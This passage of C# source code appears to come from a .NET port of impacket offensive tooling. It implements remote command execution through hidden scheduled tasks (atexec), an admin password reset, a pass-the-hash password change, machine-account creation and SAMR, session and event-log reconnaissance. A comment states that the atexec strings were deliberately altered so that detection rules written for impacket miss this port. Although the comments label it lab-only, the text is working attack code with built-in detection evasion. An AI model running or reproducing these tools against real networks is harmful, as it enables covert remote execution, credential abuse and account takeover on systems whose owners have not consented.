        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        Console.WriteLine($"changepasswd (SAMR) on {host}: changing password for {user}");
        uint rc = Samr.UnicodeChangePasswordUser2(pipe, user, oldPassword, newPassword);
        if (rc == NtStatus.Success)
        {
            Console.WriteLine($"[+] Password for {user} changed via SamrUnicodeChangePasswordUser2.");
            return 0;
        }

        Console.Error.WriteLine($"[-] SamrUnicodeChangePasswordUser2 failed: {NtStatus.Describe(rc)}");
        return 1;
    }

    case "atexec":
    {
        // atexec.py: remote command execution via the Task Scheduler (MS-TSCH over \atsvc).
        // Registers a hidden task that runs the command, redirects its output to a file under
        // %SystemRoot%\Temp, runs it, reads the output from ADMIN$\Temp over SMB, then deletes the
        // task + output file. LAB-ONLY exec primitive. Windows-only on the wire: Samba does not
        // implement MS-TSCH, so against this lab the \atsvc bind fails (reported) — validate
        // end-to-end on a Windows target.
        //
        // Behaviour matches atexec; the string tokens deliberately differ from impacket's — the
        // task XML (StartBoundary date etc., see Tsch.BuildTaskXml) AND the command line: /c vs /C,
        // %SystemRoot%\Temp vs %windir%\Temp, 1> vs >, a .log output vs .tmp, and independent
        // alphanumeric task/output names vs impacket's single 8-letter name reused for both — so a
        // brittle command/XML IOC won't catch this port. See docs/WIRE_DIFF.md.
        string _u = $"usage: {args[0]} <[domain/]user[:password]@host> <command> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, _u);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(_u); return 2; }
        string command = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        static string Alnum(int n) => new string(Enumerable.Range(0, n)
            .Select(_ => "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"[Random.Shared.Next(62)]).ToArray());
        string taskName = Alnum(10);
        string outputName = Alnum(12) + ".log";
        string taskPath = "\\" + taskName;
        string xml = Tsch.BuildTaskXml("cmd.exe", $@"/c {command} 1> %SystemRoot%\Temp\{outputName} 2>&1");

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe;
        try
        {
            pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Tsch.Pipe);
            DcerpcBindAck ack = pipe.BindAuthenticated(DcerpcInterface.Tsch, domain, user, password);
            if (!ack.Accepted)
            {
                Console.Error.WriteLine($"[-] Authenticated bind rejected (result {ack.Result}, reason {ack.Reason}).");
                return 1;
            }
        }
        catch (Exception ex) when (ex is IOException or InvalidOperationException)
        {
            Console.Error.WriteLine($"[-] Could not reach the Task Scheduler (\\{DcerpcInterface.Tsch.Pipe}): {ex.Message}");
            Console.Error.WriteLine("    This target does not expose MS-TSCH (expected on Samba); atexec needs a Windows host.");
            return 1;
        }

        Console.WriteLine($"atexec on {host}: registering task {taskPath} to run: {command}");
        uint rc = Tsch.RegisterTask(pipe, taskPath, xml);
        if (rc != 0)
        {
            Console.Error.WriteLine($"[-] SchRpcRegisterTask failed: 0x{rc:x8}");
            return 1;
        }

        try
        {
            Tsch.Run(pipe, taskPath);
            Console.WriteLine($"[+] Task started; waiting for it to run...");
            for (int i = 0; i < 10; i++)
            {
                System.Threading.Thread.Sleep(1000);
                if (Tsch.GetLastRunInfo(pipe, taskPath).HasRun)
                {
                    break;
                }
            }
        }
        finally
        {
            Tsch.Delete(pipe, taskPath);
            Console.WriteLine($"[+] Task {taskPath} deleted.");
        }

        // Read the command output from ADMIN$\Temp over SMB, then remove it.
        try
        {
            Smb2TreeConnectResult admin = client.TreeConnect($@"\\{host}\ADMIN$");
            byte[] output = client.ReadFile(admin.TreeId, $@"Temp\{outputName}");
            Console.WriteLine("---- output ----");
            Console.Write(System.Text.Encoding.UTF8.GetString(output));
            Console.WriteLine("----------------");
            client.DeleteFile(admin.TreeId, $@"Temp\{outputName}");
            client.TreeDisconnect(admin.TreeId);
        }
        catch (IOException ex)
        {
            Console.Error.WriteLine($"[!] Could not read output file: {ex.Message}");
        }

        return 0;
    }

    case "rpc-schtasks-list":
    {
        // MS-TSCH read/recon over \atsvc: SchRpcEnumFolders (6) / SchRpcEnumTasks (7) under a
        // folder. Port of impacket hSchRpcEnumFolders/hSchRpcEnumTasks (request side; response
        // PTASK_NAMES_ARRAY structs not yet ported, so raw reply stubs are hex-dumped). The read
        // cousin of atexec. LAB-ONLY recon. Windows-only: Samba does not implement MS-TSCH.
        string _u = $"usage: {args[0]} <[domain/]user[:password]@host> [folder=\\] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, _u);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string folder = args.Length > ci ? args[ci++] : "\\";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe;
        try
        {
            pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Tsch.Pipe);
            DcerpcBindAck ack = pipe.BindAuthenticated(DcerpcInterface.Tsch, domain, user, password);
            if (!ack.Accepted)
            {
                Console.Error.WriteLine($"[-] Authenticated bind rejected (result {ack.Result}, reason {ack.Reason}).");
                return 1;
            }
        }
        catch (Exception ex) when (ex is IOException or InvalidOperationException)
        {
            Console.Error.WriteLine($"[-] Could not reach the Task Scheduler (\\{DcerpcInterface.Tsch.Pipe}): {ex.Message}");
            Console.Error.WriteLine("    This target does not expose MS-TSCH (expected on Samba); needs a Windows host.");
            return 1;
        }

        Console.WriteLine($"schtasks-list on {host}: enumerating under {folder}");
        byte[] foldersReq = TschEnum.EncodeEnumFolders(folder);
        Console.WriteLine($"[>] SchRpcEnumFolders (opnum 6) request:\n{Hex.Dump(foldersReq)}");
        Console.WriteLine($"[<] response:\n{Hex.Dump(pipe.Call(6, foldersReq))}");

        byte[] tasksReq = TschEnum.EncodeEnumTasks(folder);
        Console.WriteLine($"[>] SchRpcEnumTasks (opnum 7) request:\n{Hex.Dump(tasksReq)}");
        Console.WriteLine($"[<] response:\n{Hex.Dump(pipe.Call(7, tasksReq))}");
        return 0;
    }

    case "rpc-sessions-ts":
    {
        // qwinsta-style Terminal-Services session recon (MS-TSTS, impacket tsts.py) over
        // \pipe\LSM_API_service: read the host's logged-on counts (TermSrvSession
        // RpcGetLoggedOnCount, opnum 15) and walk the session-list cursor (TermSrvEnumeration
        // RpcOpenEnum -> RpcGetEnumResult -> RpcCloseEnum, opnum 0/5/1). Request-side builders in
        // DotNetPacket.Protocols.Dcerpc.Tsts; response structs not yet ported, so raw reply stubs are
        // hex-dumped. LAB-ONLY recon. Windows-only: Samba does not serve LSM_API_service.
        string _u = $"usage: {args[0]} <[domain/]user[:password]@host> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, _u);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        Console.WriteLine($"tsts session recon on {host}:");

        // 1) logged-on counts (TermSrvSession, opnum 15)
        try
        {
            DcerpcPipe sess = DcerpcPipe.Open(client, ipc.TreeId, Tsts.TermSrvSession.Pipe);
            sess.Bind(Tsts.TermSrvSession);
            byte[] cntReq = Tsts.EncodeGetLoggedOnCount();
            Console.WriteLine($"[>] RpcGetLoggedOnCount (opnum {Tsts.OpnumGetLoggedOnCount}) request:\n{Hex.Dump(cntReq)}");
            Console.WriteLine($"[<] response:\n{Hex.Dump(sess.Call(Tsts.OpnumGetLoggedOnCount, cntReq))}");
        }
        catch (Exception ex) when (ex is IOException or InvalidOperationException)
        {
            Console.Error.WriteLine($"[-] Could not reach TermSrvSession (\\{Tsts.TermSrvSession.Pipe}): {ex.Message}");
            Console.Error.WriteLine("    This target does not expose MS-TSTS (expected on Samba); needs a Windows host.");
            return 1;
        }

        // 2) session-list cursor (TermSrvEnumeration, opnum 0 -> 5 -> 1)
        try
        {
            DcerpcPipe en = DcerpcPipe.Open(client, ipc.TreeId, Tsts.TermSrvEnumeration.Pipe);
            en.Bind(Tsts.TermSrvEnumeration);
            byte[] openReq = Tsts.EncodeOpenEnum();
            Console.WriteLine($"[>] RpcOpenEnum (opnum {Tsts.OpnumOpenEnum}) request:\n{Hex.Dump(openReq)}");
            byte[] openResp = en.Call(Tsts.OpnumOpenEnum, openReq);
            Console.WriteLine($"[<] response:\n{Hex.Dump(openResp)}");

            // phEnum (ENUM_HANDLE) is the leading 20 bytes of the reply.
            byte[] handle = openResp.Length >= 20 ? openResp[..20] : new byte[20];
            byte[] getReq = Tsts.EncodeGetEnumResult(handle, Tsts.Level1);
            Console.WriteLine($"[>] RpcGetEnumResult (opnum {Tsts.OpnumGetEnumResult}, level 1) request:\n{Hex.Dump(getReq)}");
            Console.WriteLine($"[<] response:\n{Hex.Dump(en.Call(Tsts.OpnumGetEnumResult, getReq))}");

            en.Call(Tsts.OpnumCloseEnum, Tsts.EncodeCloseEnum(handle));
        }
        catch (Exception ex) when (ex is IOException or InvalidOperationException)
        {
            Console.Error.WriteLine($"[-] TermSrvEnumeration walk failed: {ex.Message}");
        }
        return 0;
    }

    case "rpc-eventlog":
    {
        // MS-EVEN legacy remote Event Log read/recon (impacket even.py hElfr* helpers):
        // ElfrOpenELW -> ElfrNumberOfRecords -> ElfrOldestRecord -> ElfrReadELW over \eventlog.
        // Request-side builders in DotNetPacket.Protocols.Dcerpc.Even; fixed response layouts are
        // lifted inline with ByteReader. LAB-ONLY recon. Windows-only: Samba does not implement MS-EVEN.
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-eventlog <[domain/]user[:password]@host> [logname=Security] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string logName = args.Length > ci ? args[ci++] : "Security";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe;
        try
        {
            pipe = DcerpcPipe.Open(client, ipc.TreeId, Even.Interface.Pipe);
            pipe.Bind(Even.Interface);
        }
        catch (Exception ex) when (ex is IOException or InvalidOperationException)
        {
            Console.Error.WriteLine($"[-] Could not reach the Event Log (\\{Even.Interface.Pipe}): {ex.Message}");
            Console.Error.WriteLine("    This target does not expose MS-EVEN (expected on Samba); needs a Windows host.");
            return 1;
        }

        Console.WriteLine($"MS-EVEN on {host}, log \"{logName}\":");

        // ElfrOpenELW (opnum 7) -> IELF_HANDLE (20 bytes) + NTSTATUS (4)
        byte[] openResp = pipe.Call(Even.OpnumOpenELW, Even.BuildOpenELW(logName));
        var or = new ByteReader(openResp, ByteOrder.Little);
        byte[] handle = or.ReadBytes(Even.HandleLength);
        uint openStatus = or.ReadUInt32();
        Console.WriteLine($"[>] ElfrOpenELW (opnum {Even.OpnumOpenELW}):  status 0x{openStatus:X8}");
        Console.WriteLine(Hex.Dump(openResp));
        if (openStatus != 0) { pipe.Close(); client.TreeDisconnect(ipc.TreeId); return 1; }

        // ElfrNumberOfRecords (opnum 4) -> NumberOfRecords (4) + ErrorCode (4)
        byte[] numResp = pipe.Call(Even.OpnumNumberOfRecords, Even.BuildNumberOfRecords(handle));
        var nr = new ByteReader(numResp, ByteOrder.Little);
        Console.WriteLine($"[>] ElfrNumberOfRecords (opnum {Even.OpnumNumberOfRecords}): {nr.ReadUInt32()} records (status 0x{nr.ReadUInt32():X8})");

        // ElfrOldestRecord (opnum 5) -> OldestRecordNumber (4) + ErrorCode (4)
        byte[] oldResp = pipe.Call(Even.OpnumOldestRecord, Even.BuildOldestRecordNumber(handle));
        var od = new ByteReader(oldResp, ByteOrder.Little);
        Console.WriteLine($"[>] ElfrOldestRecord (opnum {Even.OpnumOldestRecord}): oldest #{od.ReadUInt32()} (status 0x{od.ReadUInt32():X8})");

        // ElfrReadELW (opnum 10): SEEK_READ|FORWARDS_READ, offset 0, MAX_BATCH_BUFF
        byte[] readResp = pipe.Call(Even.OpnumReadELW, Even.BuildReadELW(handle));
        Console.WriteLine($"[>] ElfrReadELW (opnum {Even.OpnumReadELW}) reply ({readResp.Length} bytes):");
        Console.WriteLine(Hex.Dump(readResp));

        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-setpassword":
    {
        // net rpc password / smbpasswd (SAMR admin RESET): set an arbitrary new password on a target
        // account WITHOUT knowing the old one, via SamrSetInformationUser2(UserInternal4InformationNew)
        // (opnum 58). Port of impacket's hSamrSetPasswordInternal4New. The new password is encrypted
        // under the SMB session key (key = MD5(salt || sessionKey)); needs USER_FORCE_PASSWORD_CHANGE.
        // Lab/write op. Requires privileged creds (Administrator / account operator).
        const string spUsage = "usage: rpc-setpassword <[domain/]user[:password]@host> <target-user> <new-password> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, spUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci + 1 >= args.Length) { Console.Error.WriteLine(spUsage); return 2; }
        string targetUser = args[ci++];
        string newPassword = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }
        if (client.SessionKey is null)
        {
            Console.Error.WriteLine("No SMB session key available (needed to encrypt the password buffer).");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, _) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"Could not resolve account domain '{accountDomain}'.");
            return 1;
        }
        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);

        SamrNameMapping resolved2 = Samr.LookupNames(pipe, dom.Handle, new[] { targetUser })[0];
        uint rid = resolved2.Rid;
        if (rid == 0)
        {
            Console.Error.WriteLine($"[-] User '{targetUser}' not found in {accountDomain}.");
            Samr.CloseHandle(pipe, dom.Handle);
            return 1;
        }
        SamrHandleResult uh = Samr.OpenUser(pipe, dom.Handle, rid);

        Console.WriteLine($"rpc-setpassword (SAMR admin reset) on {host}: {accountDomain}\\{targetUser} (RID {rid})");
        uint rc = Samr.SetPasswordInternal4New(pipe, uh.Handle, newPassword, client.SessionKey);
        Samr.CloseHandle(pipe, uh.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        if (rc == 0)
        {
            Console.WriteLine($"[+] Password reset for {targetUser} (SamrSetInformationUser2 / UserInternal4InformationNew).");
            return 0;
        }
        Console.Error.WriteLine($"[-] SetPassword failed: {NtStatus.Describe(rc)}");
        return 1;
    }

    case "rpc-changepw-hash":
    {
        // changepasswd (SAMR hash path): change a target account's password proving the OLD NT hash
        // (pass-the-hash password change), via SamrChangePasswordUser (opnum 38). Port of impacket's
        // hSamrChangePasswordUser. No plaintext old password, no admin rights needed (knowledge of the
        // old NT hash is the proof). Sets a NEW plaintext password (new NT + LM derived). Lab/write.
        const string cpUsage = "usage: rpc-changepw-hash <[domain/]user[:password]@host> <target-user> <old-nthash-hex> <new-password> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, cpUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci + 2 >= args.Length) { Console.Error.WriteLine(cpUsage); return 2; }
        string targetUser = args[ci++];
        string oldNtHex = args[ci++];
        string newPassword = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        byte[] oldNt;
        try { oldNt = Convert.FromHexString(oldNtHex); }
        catch { Console.Error.WriteLine("old-nthash must be 32 hex chars (the NT hash)."); return 2; }
        if (oldNt.Length != 16) { Console.Error.WriteLine("old-nthash must be 16 bytes (32 hex chars)."); return 2; }
        byte[] newNt = DotNetPacket.Protocols.Ntlm.NtlmCrypto.NtHash(newPassword);
        byte[] newLm = DotNetPacket.Protocols.Ntlm.NtlmCrypto.LmOwfV1(newPassword);

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, _) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"Could not resolve account domain '{accountDomain}'.");
            return 1;
        }
        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        SamrNameMapping resolved = Samr.LookupNames(pipe, dom.Handle, new[] { targetUser })[0];
        if (resolved.Rid == 0)
        {
            Console.Error.WriteLine($"[-] User '{targetUser}' not found in {accountDomain}.");
            Samr.CloseHandle(pipe, dom.Handle);
            return 1;
        }
        SamrHandleResult uh = Samr.OpenUser(pipe, dom.Handle, resolved.Rid);

        Console.WriteLine($"rpc-changepw-hash (SAMR SamrChangePasswordUser) on {host}: {accountDomain}\\{targetUser} (RID {resolved.Rid})");
        uint rc = Samr.ChangePasswordUser(pipe, uh.Handle, oldNt, newNt, newLm);
        Samr.CloseHandle(pipe, uh.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        if (rc == 0)
        {
            Console.WriteLine($"[+] Password changed for {targetUser} (proved old NT hash).");
            return 0;
        }
        Console.Error.WriteLine($"[-] ChangePasswordUser failed: {NtStatus.Describe(rc)} (wrong old NT hash or policy).");
        return 1;
    }

    case "rpc-addcomputer":
    {
        // addcomputer.py (SAMR method): create a machine account via SamrCreateUser2InDomain -
        // the account-creation event a SOC detects (noPac / RBCD primitive). Lab-first and
        // self-cleaning: it creates the (disabled) account, reports the RID, then DELETES it so
        // the DC is left unchanged. The password-set (SamrSetInformationUser2 UserInternal4InformationNew)
        // is available as its own command (rpc-setpassword); the enable (UserControl) stays deferred.
        const string acUsage = "usage: rpc-addcomputer <[domain/]user[:password]@host> <computer-name> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, acUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(acUsage); return 2; }
        string computerName = args[ci].EndsWith('$') ? args[ci] : args[ci] + "$";
        ci++;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, _) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"Could not resolve account domain '{accountDomain}'.");
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);

        Console.WriteLine($"addcomputer (SAMR) on {host}: creating machine account {computerName} in {accountDomain}");
        SamrCreateUserResult created = Samr.CreateUser2InDomain(
            pipe, dom.Handle, computerName, Samr.UserWorkstationTrustAccount);
        if (!created.Succeeded)
        {
            Console.Error.WriteLine($"[-] SamrCreateUser2InDomain failed: {NtStatus.Describe(created.ReturnCode)}");
            Samr.CloseHandle(pipe, dom.Handle);
            return 1;
        }

        Console.WriteLine($"[+] Created {computerName} — RID {created.Rid} (0x{created.Rid:x}), granted access 0x{created.GrantedAccess:x} (account is disabled until a password is set)");

        // Lab hygiene: remove the account we just created.
        uint delRc = Samr.DeleteUser(pipe, created.Handle);
        Console.WriteLine(delRc == 0
            ? $"[+] Deleted {computerName} again (lab left clean)."
            : $"[!] Could not delete {computerName}: {NtStatus.Describe(delRc)} — remove it manually.");

        Samr.CloseHandle(pipe, dom.Handle);
        return 0;
    }

    case "rpc-enumusers":
    {
        // Domain user enumeration via samr (the samrdump / enumdomusers behavior).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);

        Console.WriteLine($"SAM on {host} — domains: {string.Join(", ", domains.Entries.Select(d => d.Name))}");

        // The first SAM domain is the account domain (the built-in domain is second).
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is not null)
        {
            SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
            SamrEnumResult users = Samr.EnumerateUsers(pipe, dom.Handle);

            Console.WriteLine($"Users in {accountDomain} ({sid}), {users.Entries.Count}:");
            foreach (SamrRidEntry u in users.Entries)
            {
                SamrHandleResult uh = Samr.OpenUser(pipe, dom.Handle, u.Rid);
                if (uh.Success)
                {
                    SamrUserGeneral info = Samr.QueryUserGeneralInfo(pipe, uh.Handle);
                    string full = string.IsNullOrEmpty(info.FullName) ? "" : $" ({info.FullName})";
                    Console.WriteLine($"  RID {u.Rid,-6} {u.Name}{full}  primaryGroup={info.PrimaryGroupId}");
                    Samr.CloseHandle(pipe, uh.Handle);
                }
                else
                {
                    Console.WriteLine($"  RID {u.Rid,-6} {u.Name}");
                }
            }

            Samr.CloseHandle(pipe, dom.Handle);
        }
        else
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
        }

        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-dispinfo":
    {
        // Domain user display enumeration via samr SamrQueryDisplayInformation level 1
        // (the samrdump display path): RID + account-control flags + name/description/full name
        // for every user in a single enumeration, no per-user OpenUser round-trips.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        IReadOnlyList<SamrDisplayUser> users = Samr.QueryDisplayUsers(pipe, dom.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Display info for {accountDomain} ({sid}) on {host} — {users.Count} users:");
        foreach (SamrDisplayUser u in users)
        {
            string full = string.IsNullOrEmpty(u.FullName) ? string.Empty : $" \"{u.FullName}\"";
            Console.WriteLine($"  [{u.Index}] RID {u.Rid,-6} {u.AccountName}{full}");
            if (!string.IsNullOrEmpty(u.AdminComment))
            {
                Console.WriteLine($"          desc: {u.AdminComment}");
            }
            Console.WriteLine($"          flags: {u.AccountControlText}");
        }

        return 0;
    }

    case "rpc-dispgroups":
    {
        // Domain group display enumeration via samr SamrQueryDisplayInformation level 3
        // (DomainDisplayGroup): RID + SE_GROUP_* attributes + name/description for every group.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        IReadOnlyList<SamrDisplayGroup> groups = Samr.QueryDisplayGroups(pipe, dom.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Display groups for {accountDomain} ({sid}) on {host} — {groups.Count} groups:");
        foreach (SamrDisplayGroup g in groups)
        {
            Console.WriteLine($"  [{g.Index}] RID {g.Rid,-6} {g.AccountName}");
            if (!string.IsNullOrEmpty(g.AdminComment))
            {
                Console.WriteLine($"          desc: {g.AdminComment}");
            }
            Console.WriteLine($"          attrs: {g.AttributesText}");
        }

        return 0;
    }

    case "rpc-domaininfo":
    {
